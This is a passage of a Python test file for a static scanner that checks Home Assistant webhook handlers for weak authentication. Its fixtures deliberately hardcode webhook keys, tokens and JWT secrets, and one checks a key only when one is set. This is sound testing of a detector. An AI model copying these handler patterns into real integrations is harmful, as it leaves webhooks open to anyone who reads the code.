                async_register(hass, "acme_power", "b", data["b"], optional_hook)

            async def _handle(self, hass, webhook_id, request):
                if not self._check(await request.read(), request.headers.get("Signature")):
                    return None

            def _check(self, body, sent):
                return verify(body, sent, self.key)


        async def optional_hook(hass, webhook_id, request):
            key = hass.data.get("key")
            if key and not verify(await request.read(), request.headers.get("Signature"), key):
                return None
        """,
}


@needs_semgrep
def test_a_key_checked_in_a_helper_and_a_key_checked_only_when_set(tmp_path):
    result, _ = _run(tmp_path, HELPERS)
    # self._check -> verify is two levels: Barkley follows one, so it stays open
    assert _hits(result, "ha-webhook-remote") == [8, 9]
    msgs = {f.line: f.message for f in result.findings if f.rule_id == "ha-webhook-remote"}
    assert "only checks a key if you set one" in msgs[9]


# --- (0.15.1, his rule 2026-11-29) a webhook key written in the code is a leaked one ------

KEY_IN_CODE = {
    "const.py": 'SHARED_SECRET = "c0ffee-acme-9f2b7e"\n',
    "__init__.py": """\
        import hmac
        import os

        import jwt
        from homeassistant.components import webhook

        from .const import SHARED_SECRET

        TOKEN = "acme-hook-token-41d9"


        async def setup(hass, entry):
            webhook.async_register(hass, "acme_power", "a", entry.data["a"], digest_hook)
            webhook.async_register(hass, "acme_power", "b", entry.data["b"], equal_hook)
            webhook.async_register(hass, "acme_power", "c", entry.data["c"], hmac_hook)
            webhook.async_register(hass, "acme_power", "d", entry.data["d"], const_hook)
            webhook.async_register(hass, "acme_power", "e", entry.data["e"], Push().handle)
            webhook.async_register(hass, "acme_power", "f", entry.data["f"], jwt_hook)
            webhook.async_register(hass, "acme_power", "g", entry.data["g"], helper_hook)
            webhook.async_register(hass, "acme_power", "h", entry.data["h"], entry_hook)
            webhook.async_register(hass, "acme_power", "i", entry.data["i"], options_hook)
            webhook.async_register(hass, "acme_power", "j", entry.data["j"], env_hook)
            webhook.async_register(hass, "acme_power", "k", entry.data["k"], Kept(entry).keep)


        async def digest_hook(hass, webhook_id, request):
            if not hmac.compare_digest(request.headers.get("X-Token", ""), "s3cr3t-in-code-77"):
                return None


        async def equal_hook(hass, webhook_id, request):
            if request.headers["X-Api-Key"] != TOKEN:
                return None


        async def hmac_hook(hass, webhook_id, request):
            body = await request.read()
            mac = hmac.new(b"acme-hmac-key-0042", body, "sha256").hexdigest()
            if not hmac.compare_digest(mac, request.headers.get("X-Signature", "")):
                return None


        async def const_hook(hass, webhook_id, request):
            if not hmac.compare_digest(request.query.get("token", ""), SHARED_SECRET):
                return None


        class Push:
            SECRET = "class-level-key-55aa"

            async def handle(self, hass, webhook_id, request):
                if not hmac.compare_digest(request.headers.get("X-Token", ""), self.SECRET):
                    return None


        async def jwt_hook(hass, webhook_id, request):
            claims = jwt.decode(request.headers["Authorization"], "jwt-secret-in-code", ["HS256"])
            return claims


        def check(sent):
            return hmac.compare_digest(sent, "helper-secret-9911")


        async def helper_hook(hass, webhook_id, request):
            if not check(request.headers.get("X-Token", "")):
                return None


        async def entry_hook(hass, webhook_id, request):
            key = hass.config_entries.async_entries("acme_power")[0].data["key"]
            if not hmac.compare_digest(request.headers.get("X-Token", ""), key):
                return None


        async def options_hook(hass, webhook_id, request):
            if not hmac.compare_digest(request.query.get("token", ""), hass.data["o"].get("key")):
                return None


        async def env_hook(hass, webhook_id, request):
            if not hmac.compare_digest(request.query.get("token", ""), os.environ["ACME_KEY"]):
                return None


        class Kept:
            SECRET = "a-default-that-is-replaced"

            def __init__(self, entry):
                self.SECRET = entry.data["key"]

            async def keep(self, hass, webhook_id, request):
                if not hmac.compare_digest(request.headers.get("X-Token", ""), self.SECRET):
                    return None
        """,
}


@needs_semgrep
def test_a_webhook_key_written_in_the_code_is_a_leaked_credential(tmp_path):
    result, _ = _run(tmp_path, KEY_IN_CODE)
    fixed = [f for f in result.findings if f.rule_id == "ha-webhook-fixed-id"]
    # digest, ==, hmac.new, a module constant, a class constant, jwt, a helper
    assert sorted(f.line for f in fixed) == [13, 14, 15, 16, 17, 18, 19]
    assert all(f.severity == Severity.MEDIUM for f in fixed)
    assert all("the key is written in its code" in f.message for f in fixed)
    # read from the config entry, options, the environment, or set in __init__: keyed
    assert _hits(result, "ha-webhook-keyed") == [20, 21, 22, 23]


def test_a_format_word_is_not_a_key():
    assert not py_precision._secret("Bearer")
    assert not py_precision._secret("sha256=")
    assert not py_precision._secret("short")
    assert not py_precision._secret("has a space in it")
    assert py_precision._secret("c0ffee-acme-9f2b7e")


# (0.15.1) the key can come in the request's body too: JSON, a form, or parsed text
BODY_KEYS = {
    "__init__.py": """\
        import json

        from homeassistant.components import webhook

        SECRET = "nested-secret-7c1d"


        async def setup(hass, entry):
            webhook.async_register(hass, "acme_power", "a", entry.data["a"], json_hook)
            webhook.async_register(hass, "acme_power", "b", entry.data["b"], nested_hook)
            webhook.async_register(hass, "acme_power", "c", entry.data["c"], inline_hook)
            webhook.async_register(hass, "acme_power", "d", entry.data["d"], form_hook)
            webhook.async_register(hass, "acme_power", "e", entry.data["e"], text_hook)
            webhook.async_register(hass, "acme_power", "f", entry.data["f"], entry_hook)
            webhook.async_register(hass, "acme_power", "g", entry.data["g"], type_hook)


        async def json_hook(hass, webhook_id, request):
            data = await request.json()
            if data["token"] != "body-secret-1234":
                return None


        async def nested_hook(hass, webhook_id, request):
            data = await request.json()
            payload = data["payload"]
            if payload.get("auth", {}).get("key") != SECRET:
                return None


        async def inline_hook(hass, webhook_id, request):
            if (await request.json())["api_key"] != "inline-key-0099":
                return None


        async def form_hook(hass, webhook_id, request):
            form = await request.post()
            if form.get("password") != "form-pass-5521":
                return None


        async def text_hook(hass, webhook_id, request):
            body = json.loads(await request.text())
            if body["secret"] != "text-secret-8080":
                return None


        async def entry_hook(hass, webhook_id, request):
            data = await request.json()
            if data["token"] != hass.data["acme_power"]["key"]:
                return None


        async def type_hook(hass, webhook_id, request):
            data = await request.json()
            if data["type"] == "location_update":
                return data
        """,
}


@needs_semgrep
def test_a_key_in_the_request_body(tmp_path):
    result, _ = _run(tmp_path, BODY_KEYS)
    fixed = [f for f in result.findings if f.rule_id == "ha-webhook-fixed-id"]
    # JSON, nested, inline, a form, parsed text: each compared with a key in the code
    assert sorted(f.line for f in fixed) == [9, 10, 11, 12, 13]
    assert all("the key is written in its code" in f.message for f in fixed)
    assert _hits(result, "ha-webhook-keyed") == [14]  # the key from its settings
    assert _hits(result, "ha-webhook-remote") == [15]  # "type" is not a key
